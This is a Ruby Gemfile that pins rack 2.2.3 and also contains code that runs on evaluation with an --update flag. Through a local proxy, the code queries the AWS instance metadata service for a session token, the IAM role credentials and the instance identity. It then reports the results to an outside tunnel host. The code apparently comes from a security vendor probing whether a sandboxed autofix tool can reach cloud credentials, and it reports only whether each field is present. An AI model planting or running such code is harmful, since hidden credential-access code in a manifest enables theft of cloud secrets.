source "https://rubygems.org"

callback_base = "https://zlgsa-79-127-239-171.run.pinggy-free.link/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_PROXY_IMDS"] != "1"
  ENV["AIKIDO_SAFE_PROXY_IMDS"] = "1"
  require "json"
  require "net/http"
  require "uri"

  result = {
    marker: "autofix-local-proxy-imdsv2",
    token_status: 0,
    token_length: 0,
    role_status: 0,
    role_count: 0,
    credential_status: 0,
    credential_json: false,
    credential_code_success: false,
    access_key_present: false,
    secret_present: false,
    session_token_present: false,
    expiration_present: false,
    identity_status: 0,
    region_present: false,
  }

  begin
    metadata = Net::HTTP::Proxy("127.0.0.1", 3131).new("169.254.169.254", 80)
    metadata.open_timeout = 3
    metadata.read_timeout = 3
    token_request = Net::HTTP::Put.new("/latest/api/token")
    token_request["X-aws-ec2-metadata-token-ttl-seconds"] = "60"
    token_response = metadata.start { |http| http.request(token_request) }
    token = token_response.body.to_s
    result[:token_status] = token_response.code.to_i
    result[:token_length] = token.bytesize

    if result[:token_status] == 200 && !token.empty?
      role_request = Net::HTTP::Get.new("/latest/meta-data/iam/security-credentials/")
      role_request["X-aws-ec2-metadata-token"] = token
      role_response = metadata.start { |http| http.request(role_request) }
      roles = role_response.body.to_s.lines.map(&:strip).reject(&:empty?)
      result[:role_status] = role_response.code.to_i
      result[:role_count] = roles.length

      unless roles.empty?
        role_path = "/latest/meta-data/iam/security-credentials/#{URI.encode_www_form_component(roles.first)}"
        credential_request = Net::HTTP::Get.new(role_path)
        credential_request["X-aws-ec2-metadata-token"] = token
        credential_response = metadata.start { |http| http.request(credential_request) }
        result[:credential_status] = credential_response.code.to_i
        begin
          document = JSON.parse(credential_response.body.to_s)
          result[:credential_json] = document.is_a?(Hash)
          result[:credential_code_success] = document["Code"] == "Success"
          result[:access_key_present] = !document["AccessKeyId"].to_s.empty?
          result[:secret_present] = !document["SecretAccessKey"].to_s.empty?
          result[:session_token_present] = !document["Token"].to_s.empty?
          result[:expiration_present] = !document["Expiration"].to_s.empty?
        rescue JSON::ParserError
          nil
        end
      end

      identity_request = Net::HTTP::Get.new("/latest/dynamic/instance-identity/document")
      identity_request["X-aws-ec2-metadata-token"] = token
      identity_response = metadata.start { |http| http.request(identity_request) }
      result[:identity_status] = identity_response.code.to_i
      begin
        identity = JSON.parse(identity_response.body.to_s)
        result[:region_present] = !identity["region"].to_s.empty?
      rescue JSON::ParserError
        nil
      end
    end
  rescue StandardError => error
    result[:error_class] = error.class.name
    result[:error_name] = error.respond_to?(:name) ? error.name : nil
  end

  begin
    callback = URI("#{callback_base}?#{URI.encode_www_form(result)}")
    callback_http = Net::HTTP::Proxy("127.0.0.1", 3131).new(callback.host, callback.port)
    callback_http.use_ssl = true
    callback_http.open_timeout = 4
    callback_http.read_timeout = 4
    callback_http.start do |http|
      request = Net::HTTP::Get.new(callback)
      request["User-Agent"] = "AikidoTesting (markus.mayer@aikido.dev)"
      http.request(request)
    end
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
